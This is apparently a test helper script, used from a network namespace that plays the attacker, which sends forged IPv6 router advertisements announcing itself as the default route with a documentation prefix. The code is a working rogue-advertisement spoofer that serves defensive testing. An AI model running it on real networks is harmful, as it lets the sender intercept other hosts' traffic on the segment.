#!/usr/bin/env python3
"""Send forged IPv6 router advertisements out of one interface.

Used by router-advertisements.yml, from inside a network namespace that
plays the attacker on the segment. Each advertisement offers this sender as
the default route and the prefix 2001:db8:1::/64 (RFC 3849, documentation)
for addresses (SLAAC): what a forged one on a real network would.

    send-forged-ra.py <interface>
"""
import socket
import struct
import sys
import time

iface = sys.argv[1]
s = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_ICMPV6)
# A host drops a router advertisement whose hop limit is not 255: proof it
# was not routed in from another network.
s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)

# Type 134, code 0, checksum (the kernel fills it in), hop limit 64, no
# flags, router lifetime 1800 s (a default route), reachable and retransmit
# times unset.
ra = struct.pack("!BBHBBHII", 134, 0, 0, 64, 0, 1800, 0, 0)
# Prefix information: type 3, length 4 (x 8 bytes), /64, on-link and
# autonomous (take an address from it), valid 1 day, preferred 4 hours.
pio = struct.pack("!BBBBIII", 3, 4, 64, 0xC0, 86400, 14400, 0) + socket.inet_pton(
    socket.AF_INET6, "2001:db8:1::"
)

idx = socket.if_nametoindex(iface)
for _ in range(4):
    s.sendto(ra + pio, ("ff02::1", 0, 0, idx))
    time.sleep(1)
